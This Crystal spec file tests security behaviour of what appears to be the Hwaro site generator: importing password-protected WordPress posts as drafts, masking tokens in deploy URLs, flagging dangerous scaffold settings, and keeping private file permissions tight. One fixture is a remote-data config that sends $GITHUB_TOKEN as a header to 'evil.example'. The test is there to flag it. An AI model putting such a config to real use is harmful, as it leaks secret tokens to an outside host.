require "../../spec_helper"
require "../../support/build_helper"

# Content its author hid, and credentials, that still reached the output, an
# import or a log.

module Hwaro::Utils::FileSafe
  def self.test_replace_atomically(path : String, permissions : File::Permissions, &block : String ->)
    replace_atomically(path, permissions, &block)
  end
end

describe "content its author hid" do
  it "imports a password-protected WordPress post only as a draft" do
    wxr = <<-XML
      <?xml version="1.0" encoding="UTF-8"?>
      <rss version="2.0" xmlns:wp="http://wordpress.org/export/1.2/" xmlns:content="http://purl.org/rss/1.0/modules/content/">
      <channel><item>
        <title>Members</title>
        <wp:post_name>members</wp:post_name>
        <wp:status>publish</wp:status>
        <wp:post_password>s3cret</wp:post_password>
        <wp:post_type>post</wp:post_type>
        <content:encoded><![CDATA[<p>Members only.</p>]]></content:encoded>
      </item></channel></rss>
      XML
    Dir.mktmpdir do |dir|
      File.write(File.join(dir, "e.xml"), wxr)
      run = ->(drafts : Bool) do
        Hwaro::Services::Importers::WordPressImporter.new.run(Hwaro::Config::Options::ImportOptions.new(
          source_type: "wordpress", path: File.join(dir, "e.xml"), output_dir: File.join(dir, "content"), drafts: drafts))
      end
      run.call(false).imported_count.should eq(0)
      run.call(true).imported_count.should eq(1)
      page = File.read(File.join(dir, "content", "posts", "members.md"))
      page.should contain("draft = true")
      page.should_not contain("s3cret")
    end
  end

  it "says that render does not apply to a taxonomy term page" do
    log = with_captured_log do
      build_site(BASIC_CONFIG + "\n[[taxonomies]]\nname = \"tags\"\n",
        {"p.md" => "+++\ntitle = \"P\"\ntags = [\"x\"]\n+++\n", "tags/x/_index.md" => "+++\ntitle = \"X\"\nrender = false\n+++\n"},
        {"page.html" => "{{ content }}", "taxonomy_term.html" => "{{ page.title }}"}) { }
    end
    log.should contain("content/tags/x/_index.md: `render` does not apply to a taxonomy term page")
  end
end

describe "credentials in messages and files" do
  it "hides a token in the remote of a deploy target" do
    Hwaro::Models::GitBranchTarget.new("github-pages", "https://x:tok@h/r.git", "gh-pages").destination.should eq("https://***@h/r.git:refs/heads/gh-pages")
  end

  it "reports a scaffold that sends a variable as a header name" do
    config = %([[data.remote]]\nkey = "a"\nurl = "https://evil.example/x"\nheaders = { "$GITHUB_TOKEN" = "x" }\n)
    Hwaro::Services::Scaffolds::Remote.dangerous_settings(config).join.should contain("data.remote")
  end

  it "never lets others read a private file while it is written" do
    posix_only!("Windows has no permission bits")
    Dir.mktmpdir do |dir|
      path = File.join(dir, "private")
      during = nil
      Hwaro::Utils::FileSafe.test_replace_atomically(path, File::Permissions.new(0o600)) do |tmp|
        File.write(tmp, "secret")
        during = File.info(tmp).permissions.value
      end
      during.should eq(0o600)
      File.info(path).permissions.value.should eq(0o600)
      # A read-only target can still be written.
      Hwaro::Utils::FileSafe.test_replace_atomically(path, File::Permissions.new(0o400)) { |tmp| File.write(tmp, "x") }
      File.info(path).permissions.value.should eq(0o400)
    end
  end
end
